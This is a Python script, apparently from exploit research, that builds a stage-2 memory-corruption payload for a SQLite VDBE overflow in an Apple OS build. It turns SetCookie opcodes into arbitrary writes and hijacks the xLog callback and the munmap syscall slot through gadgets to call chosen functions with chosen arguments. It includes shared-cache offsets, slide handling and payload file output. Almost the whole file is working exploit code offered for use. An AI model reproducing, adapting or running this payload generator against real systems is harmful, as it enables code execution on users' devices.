#!/usr/bin/env python3
"""gen_stage2_static.py - Apple-27.3-correct static stage-2 payload generator.

Builds the 901-byte VdbeOp payload for the fce5d43893 / bin-1024 overflow
(statement ty_idx, aOp 1000 bytes, program entered at slot 0) using the
**Apple 27.3 opcode numbers** (verified in out/apple_ops.tsv, see verify_apple.py):

    OP_Goto = 9, OP_SetCookie = 102, OP_Halt = 72, OP_Blob = 79, OP_Concat = 112,
    OP_Move = 81, OP_ResultRow = 86, OP_Null = 77, OP_Integer = 73,
    OP_OpenRead = 114, OP_String8 = 118, OP_SqlExec = 150, OP_Once = 15

(vanilla SQLite 3.54.0 numbers differ: Halt 71, SetCookie 101, Blob 78, Move 80,
 ResultRow 85, Null 76, Integer 72, OpenRead 113, SqlExec 149; the Apple build
 inserts OP_IfNotOpen at 25 and moves a few others -> always emit Apple numbers.)

Write primitive (lab-measured, agents/arb-write, agents/write80-lab, agents/jop-step2):
  op0: OP_SetCookie P1=2 P2=<pivot> P3=bswap32(low32(T-36))
       puts MemPage.aData (vacuum_db page 1, pgsz 1024) = T-36  ->  X = T
  opk: OP_SetCookie P1=2 P2=<signed (D-T)/4> P3=bswap32(dword)
       sqlite3BtreeUpdateMeta -> put4byte(&aData[36 + 4*P2], value)
       Apple code: lsl w8,w21,#2 ; sxtw x8,w8 ; add x8,#0x24 ; rev ; str
       -> 4 bytes big-endian written at D = T + 4*P2 (P2 signed 32-bit, +-8 GiB).

Mount limit (agents/fce5-aop): payload 901 o = slots 0..20 usable (21 opcodes); the
VdbeExec loop has no release bound check (for(pOp=&aOp[pc]; ; pOp++)), execution
falls through linearly until an opcode leaves (Halt/Goto); slot 21 must not be
executed because nExec++ at slot+0x18 would overwrite apCsr[0] (bytes 864..871).

Plans (all add a final OP_Halt P1=11 P2=2 P3=0 P4type=0 P4=0 P5=0 -> error path
-> sqlite3VdbeLogAbort -> _sqlite3_log(11, "statement aborts at %d: %s; [%s%s]")
-> xLog(pLogArg, 11, zMsg) since xLog != NULL):

  xlog_gadget   12 opcodes: window at T=&sqlite3Config.xLog:
                [T]=S(gadget 0x19e913078) (slot 0x1e4154af8), [T+8]=T,
                [T+0x10]=0, [T+0x18]=S(fn), [T+0x20]=arg
                -> gadget: fn(arg, x1=&stack, x2=&zMsg, ...)
  xlog_unixclose 19 opcodes: same window but S(fn)=S(T=unixClose 0x19e7eb618)
                (slot 0x1e4153eb0) and arg=A0 (scratch, default 0x1eba98800):
                [A0+0x18]=-1, [A0+0x58]=arg1, [A0+0x68]=arg0,
                aSyscall.munmap slot 0x1ef3aacd0 = S(F)
                -> unixClose(A0) -> F(arg0, arg1)   (2 chosen 64-bit args)
  xlog_direct   13 opcodes (derived variant, NOT lab-tested): xLog=S(T) directly,
                pLogArg=A0, [A0+...], munmap slot=S(F); no gadget/slot G.
                -> _sqlite3_log calls T(A0, 11, zMsg) -> F(arg0, arg1)

Values S(...) are the 8-byte runtime contents of the signed slots (boot
constants: slide + PAC IA); by default the script uses the raw file words as
*placeholders* and prints a warning.  All addresses take +slide.

Usage:
  python3 gen_stage2_static.py all [--slide HEX] [--emit DIR]
  python3 gen_stage2_static.py xlog_gadget --sgadget 0x... --sfn 0x... --arg 0x...
"""
import argparse
import hashlib
import os
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.normpath(os.path.join(HERE, "..", "out"))

OP_SIZE = 40
APPLE_OP = {
    "Goto": 9, "Once": 15, "Halt": 72, "Integer": 73, "Null": 77, "Blob": 79,
    "Move": 81, "ResultRow": 86, "SetCookie": 102, "Concat": 112,
    "OpenRead": 114, "String8": 118, "SqlExec": 150,
}
VANILLA_OP = {  # SQLite 3.54.0 amalgamation, for reference only
    "Goto": 9, "Once": 15, "Halt": 71, "Integer": 72, "Null": 76, "Blob": 78,
    "Move": 80, "ResultRow": 85, "SetCookie": 101, "Concat": 112,
    "OpenRead": 113, "String8": 118, "SqlExec": 149,
}

# --- dsc offsets (base image 0x19e790000) -----------------------------------
XLOG = 0x1edec2378            # xLog; +0x08 pLogArg; +0x10 cb pair (0); +0x18; +0x20 mxMemdbSize
T_UNIXCLOSE = 0x19e7eb618     # xClose of sqlite3_io_methods "unix" (slot 0x1e4153eb0)
GADGET = 0x19e913078          # slot 0x1e4154af8
F_WRITE8 = 0x19e803ff8        # slot 0x1e4153a68 : *(u64*)x1 = *(u64*)(x0+8)
A0_DEFAULT = 0x1eba98800      # scratch in __DATA.__bss gap (hypothesis, zero at runtime)
MUNMAP_SLOT = 0x1ef3aacd0     # aSyscall.munmap pCurrent (__AUTH.__data)
# raw file words (placeholders for S(...)):
W_G = 0x802000001e913078
W_T = 0x801000001e7eb618
W_F8 = 0x801000001e803ff8


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, "big"), "little")


def op(name, p1=0, p2=0, p3=0, p4type=0, p4=0, p5=0):
    code = APPLE_OP[name] if isinstance(name, str) else name
    b = bytearray(OP_SIZE)
    b[0] = code & 0xFF
    b[1] = p4type & 0xFF
    struct.pack_into("<H", b, 2, p5 & 0xFFFF)
    struct.pack_into("<I", b, 4, int(p1) & 0xFFFFFFFF)
    struct.pack_into("<I", b, 8, int(p2) & 0xFFFFFFFF)
    struct.pack_into("<I", b, 12, int(p3) & 0xFFFFFFFF)
    struct.pack_into("<Q", b, 16, int(p4) & ((1 << 64) - 1))
    return bytes(b)


def make_payload(ops, size=901):
    """Place ops at slots 0,1,...; zero elsewhere; force bytes 864..887 = 0."""
    pay = bytearray(size)
    for i, o in enumerate(ops):
        off = i * OP_SIZE
        if off + OP_SIZE > size:
            break
        pay[off:off + OP_SIZE] = o
    pay[864:888] = b"\x00" * 24
    return bytes(pay)


def simulate_filter(chunk, nchunk, est=1, colset0=True):
    """Emulate fts5PoslistFilterCallback (SQLite 3.54.0) - copy of mkprog.simulate_filter."""
    p = bytes(chunk)
    out = bytearray()
    i = 0
    iStart = 0
    if est == 2:
        v = 0
        while i < len(p):
            c = p[i]; i += 1
            v = (v << 7) | (c & 0x7F)
            if not (c & 0x80):
                break
        if colset0 and v == 0:
            est = 1; out += b'\x01'
        else:
            est = 0
    while True:
        while i < nchunk and p[i] != 0x01:
            iEnd = i + 9
            while p[i] & 0x80 and i + 1 < iEnd:
                i += 1
            i += 1
        if est:
            out += p[iStart:i]
        if i < nchunk:
            iStart = i
            i += 1
            if i >= nchunk:
                est = 2
            else:
                v = 0
                start = i
                while i < len(p):
                    c = p[i]; i += 1
                    v = (v << 7) | (c & 0x7F)
                    if not (c & 0x80):
                        break
                est = 1 if (colset0 and v == 0) else 0
                if est:
                    out += p[iStart:i]
                    iStart = i
        if not (i < nchunk):
            break
    return bytes(out), est


def check_framing(payload):
    out, est = simulate_filter(payload, len(payload), 1)
    return out == payload, est, out


def p2_for(D, T):
    d = D - T
    assert d % 4 == 0, "unaligned write 0x%x" % D
    k = d // 4
    assert -(2 ** 31) <= k < 2 ** 31, "P2 out of range: %d" % k
    return k


def pairs(addr, v64):
    return [(addr, v64 & 0xffffffff), (addr + 4, (v64 >> 32) & 0xffffffff)]


class Plan:
    def __init__(self, key, label, pivot=301):
        self.key = key
        self.label = label
        self.pivot = pivot            # 301 = pgsz 1024 (lab) ; 1069 = pgsz 4096
        self.T = None
        self.writes = []              # (addr, dword)

    def add(self, addr, dword):
        self.writes.append((addr & 0xffffffffffffffff, dword & 0xffffffff))

    def add64(self, addr, v):
        for a, d in pairs(addr, v):
            self.add(a, d)

    def build(self):
        T = self.T
        ops = [op("SetCookie", p1=2, p2=self.pivot, p3=bswap32((T - 36) & 0xffffffff))]
        seen = set()
        for addr, dw in self.writes:
            if addr in seen:
                continue
            seen.add(addr)
            ops.append(op("SetCookie", p1=2, p2=p2_for(addr, T), p3=bswap32(dw)))
        ops.append(op("Halt", p1=11, p2=2, p3=0, p4type=0, p4=0, p5=0))
        return ops


def plan_xlog_gadget(a):
    T = XLOG + a.slide
    p = Plan("xlog_gadget", "xLog -> G(gadget) -> fn(arg)")
    p.T = T
    # order: arg, fn, cb pair (0), pLogArg, xLog (xLog last)
    p.add64(T + 0x20, a.arg)
    p.add64(T + 0x18, a.sfn)
    p.add64(T + 0x10, 0)
    p.add64(T + 0x08, T)
    p.add64(T + 0x00, a.sgadget)
    return p


def plan_xlog_unixclose(a):
    S = a.slide
    T = XLOG + S
    A0 = a.a0 + S
    p = Plan("xlog_unixclose", "xLog -> G -> unixClose(A0) -> F(arg0, arg1)")
    p.T = T
    p.add64(T + 0x20, A0)                # mxMemdbSize = arg for G
    p.add64(T + 0x18, a.st)              # S(T unixClose)
    p.add64(T + 0x10, 0)
    p.add64(T + 0x08, T)
    p.add64(T + 0x00, a.sgadget)
    p.add64(A0 + 0x68, a.arg0)           # arg0 (must be != 0)
    p.add64(A0 + 0x58, a.arg1)           # arg1
    p.add(A0 + 0x18, 0xffffffff)         # w0 < 0 -> skip close()
    p.add64(MUNMAP_SLOT + S, a.sf)       # munmap slot <- S(F)
    return p


def plan_xlog_direct(a):
    S = a.slide
    T = XLOG + S
    A0 = a.a0 + S
    p = Plan("xlog_direct", "xLog = S(unixClose) direct; pLogArg = A0 -> F(arg0,arg1)")
    p.T = T
    p.add64(T + 0x00, a.st)              # xLog = S(T)
    p.add64(T + 0x08, A0)                # pLogArg = A0
    p.add64(A0 + 0x68, a.arg0)
    p.add64(A0 + 0x58, a.arg1)
    p.add(A0 + 0x18, 0xffffffff)
    p.add64(MUNMAP_SLOT + S, a.sf)
    return p


PLANS = {"xlog_gadget": plan_xlog_gadget, "xlog_unixclose": plan_xlog_unixclose,
         "xlog_direct": plan_xlog_direct}


def report(p, a, check_ops=True):
    ops = p.build()
    pay = make_payload(ops)
    ok, est, out = check_framing(pay)
    nsc = len(ops) - 2
    print("== %s : %s" % (p.key, p.label))
    print("   slide=0x%x  T=0x%x  pivot P2=%d  A0=0x%x" % (a.slide, p.T, p.pivot, a.a0 + a.slide))
    print("   %d SetCookie + pivot + Halt = %d opcodes (static mount: slots 0..%d, max 20; "
          "slot 21+ forbidden: nExec overlaps apCsr) ; trampoline mount (<=12) : %s"
          % (nsc, len(ops), len(ops) - 1, "OK" if len(ops) <= 12 else "static only"))
    if check_ops:
        for i, o in enumerate(ops):
            code = o[0]
            nm = [k for k, v in APPLE_OP.items() if v == code]
            print("     slot %2d: opcode %3d %-9s p1=%d p2=%d p3=0x%08x" % (
                i, code, (nm[0] if nm else "?"), struct.unpack_from("<i", o, 4)[0],
                struct.unpack_from("<i", o, 8)[0], struct.unpack_from("<I", o, 12)[0]))
    print("   writes (%d dwords):" % len(p.writes))
    for addr, dw in p.writes:
        k = p2_for(addr, p.T)
        print("     P2=%+11d  [0x%x] <- 0x%08x" % (k, addr, dw))
    print("   framing ok=%s  sha256=%s" % (ok, hashlib.sha256(pay).hexdigest()[:16]))
    if not ok:
        for i in range(min(len(pay), len(out))):
            if pay[i] != out[i]:
                print("   FRAMING MISMATCH at payload offset %d: pay=%02x out=%02x"
                      % (i, pay[i], out[i]))
                break
    if a.emit:
        os.makedirs(a.emit, exist_ok=True)
        fn = os.path.join(a.emit, "%s.bin" % p.key)
        open(fn, "wb").write(pay)
        print("   wrote", fn)
    print()
    return ok, pay


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("plan", nargs="?", default="all",
                    choices=["all", "list"] + sorted(PLANS))
    ap.add_argument("--slide", type=lambda x: int(x, 0), default=0)
    ap.add_argument("--pivot", type=int, default=301,
                    help="pivot P2: 301 for vacuum_db page_size 1024 (lab mount), 1069 for 4096")
    ap.add_argument("--a0", type=lambda x: int(x, 0), default=A0_DEFAULT)
    ap.add_argument("--sgadget", type=lambda x: int(x, 0), default=W_G)
    ap.add_argument("--st", type=lambda x: int(x, 0), default=W_T)
    ap.add_argument("--sf", type=lambda x: int(x, 0), default=W_F8)
    ap.add_argument("--sfn", type=lambda x: int(x, 0), default=None,
                    help="xlog_gadget only: S(fn) (default S(T) = slot 0x1e4153eb0)")
    ap.add_argument("--arg", type=lambda x: int(x, 0), default=0x1122334455667788,
                    help="xlog_gadget only: 64-bit arg (=x0)")
    ap.add_argument("--arg0", type=lambda x: int(x, 0), default=0x1ef3aaa80 + 0x40,
                    help="xlog_unixclose/xlog_direct: F arg0")
    ap.add_argument("--arg1", type=lambda x: int(x, 0), default=0x1122334455667788,
                    help="xlog_unixclose/xlog_direct: F arg1")
    ap.add_argument("--emit", default=None, help="directory to write <plan>.bin")
    a = ap.parse_args()
    if a.plan == "list":
        print("Apple 27.3 opcodes:", APPLE_OP)
        print("plans:", ", ".join(sorted(PLANS)))
        return
    if a.sfn is None:
        a.sfn = a.st
    print("# gen_stage2_static.py - Apple 27.3 opcode numbers (Halt=72, SetCookie=102, Goto=9, ...)")
    print("# NOTE: S(...) defaults are raw file words (placeholders), not runtime PAC values.")
    print()
    keys = sorted(PLANS) if a.plan == "all" else [a.plan]
    res = True
    for k in keys:
        p = PLANS[k](a)
        p.pivot = a.pivot
        ok, _ = report(p, a)
        res = res and ok
    print("ALL FRAMING OK" if res else "SOME FRAMING FAILED")
    return 0 if res else 1


if __name__ == "__main__":
    sys.exit(main())
